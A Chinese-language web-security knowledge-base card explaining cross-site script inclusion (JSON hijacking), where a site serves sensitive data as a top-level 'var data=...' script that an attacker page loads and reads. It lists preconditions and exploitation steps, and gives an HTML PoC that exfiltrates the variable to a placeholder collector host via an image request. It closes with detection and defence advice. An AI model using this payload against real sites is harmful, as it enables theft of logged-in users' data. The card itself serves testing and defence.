---
id: web-generic-xssi-js-global-variable-script-include-read
title: 跨站脚本包含最简形态：数据端点以 var data=... 顶层赋值返回 JS，攻击页 script 标签加载后直接读全局变量拿数据
type: scenario
domain: web
path: web/generic
technique: xssi-js-global-variable-script-include-read
tags:
- web
- xssi
- json-hijacking
- cross-origin
- script-include
- javascript
- data-exfiltration
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1538
  verified_at: '2026-12-22T16:05:02+08:00'
  notes: 已对照原文核对：原文第 4 节 json 劫持示例 var data 赋值与 script 包含直接读全局变量一致；与动态 JS 钩子型 XSSI 卡边界成立；未执行 PoC
url: /docs/web/generic/web-generic-xssi-js-global-variable-script-include-read/
draft: false
kb_aliases:
- JSON 劫持
- JSON hijacking
- JS 变量赋值跨域读取
- var data 跨域读取
- script 标签读全局变量
- 跨站脚本包含全局变量
---

## 一句话结论

目标站把数据以 `var data = "..."` 这类顶层 JS 赋值放在可跨域加载的 JS 文件里时，攻击者页面用 `<script src>` 引入该文件，变量就在攻击者页面的全局作用域被创建，攻击者脚本直接读取即可拿到数据——不需要 callback 参数，也不需要覆写任何内置方法。

## 原理

- `<script src>` 不受同源策略限制；经典脚本在**引用它的页面**（攻击者页面）的全局作用域执行。
- 顶层 `var data = "..."` 会在执行脚本的全局对象上创建 `data` 属性，所以 A 页面加载 `http://b.test.com/data.js` 之后，A 页面自己的脚本可以直接读 `data`。数据是 B 源数据，执行上下文却是 A 源，同源策略不参与。
- 这是跨站脚本包含（XSSI）的最简形态，也是原文所称「json 劫持」的示例：B 站 data 文件内容就是 `var data="I am from B site!!!"`。
- 与 JSONP 劫持的区别：不需要端点支持 `callback` 参数；与动态 JS 钩子型 XSSI 的区别：数据以可读的全局变量形式出现，无需覆写 `Array.prototype`/setter 等钩子。
- 若数据依赖会话（如当前用户信息），请求会带上受害者在 B 域的 Cookie；Cookie 的 `SameSite` 设置与第三方 Cookie 拦截决定跨站 script 请求能否带上会话。

## 触发条件

- 目标站存在返回 JS 的数据端点（`Content-Type: application/javascript` 等），响应体以顶层 `var x = ...`（或等价形式）把敏感数据赋给全局标识符；
- 该端点可被跨域 `<script src>` 加载（无 Referer/Origin 校验、无 `Cross-Origin-Resource-Policy` 限制）；
- 若数据依赖登录态，受害者需已登录且会话 Cookie 能随跨站子资源请求发送；
- 攻击者能把恶意页面投递给受害者，并有接收外带数据的服务器。

## 利用步骤

1. 枚举返回 JS 的端点，检查响应是否形如 `var data = "..."` 且含敏感数据。
2. 攻击页面用 `<script src="http://b.test.com/data.js">` 引入该文件。
3. 在后续脚本里直接读取全局变量 `data` 并外带。
4. 若端点返回的是 JSON 数组等无法直接读的形态，改用覆写内置钩子的 XSSI 手法或 JSONP 劫持。

## PoC

```html
<!-- 攻击者页面 -->
<script src="http://b.test.com/data.js"></script>
<script>
  // data.js 内容：var data="I am from B site!!!";
  new Image().src = 'http://a.test.com/collect?d=' + encodeURIComponent(data);
</script>
```

说明：仅用于授权测试；示例域名均为占位。原文的 A 站取数代码在截图中（kb next 未下载到本地），本 PoC 按原文文字描述还原。

## 变体与关联

- 动态 JS 内嵌敏感数据需覆写内置钩子才能截获的 XSSI 形态 [[web-generic-xssi-dynamic-js-sensitive-data-prototype-hook]]
- JSONP 劫持（端点支持 callback 参数）[[web-generic-jsonp-hijack-script-credential-read-token-theft]]
- CORS 通配允许 ajax 直接读取 [[web-generic-cors-wildcard-star-anonymous-read]]
- 同篇的其他跨源读取通道：window.name [[web-generic-window-name-cross-origin-data-transfer]]、location.hash [[web-generic-iframe-location-hash-cross-origin-data-relay]]、document.domain [[web-generic-xss-document-domain-relaxation-subdomain-xss-escalation]]

## 检测与防御

- 防御：不要把敏感数据生成进可跨域加载的 JS 文件；必须下发时改为要求自定义头/一次性 nonce 的接口；对 JS 响应加 `Cross-Origin-Resource-Policy: same-origin`，校验 `Sec-Fetch-Site`/Referer/Origin。
- 检测：数据 JS 响应中出现用户相关字段；来自异常 Referer 的 JS 请求；会话数据在其他来源被复用。
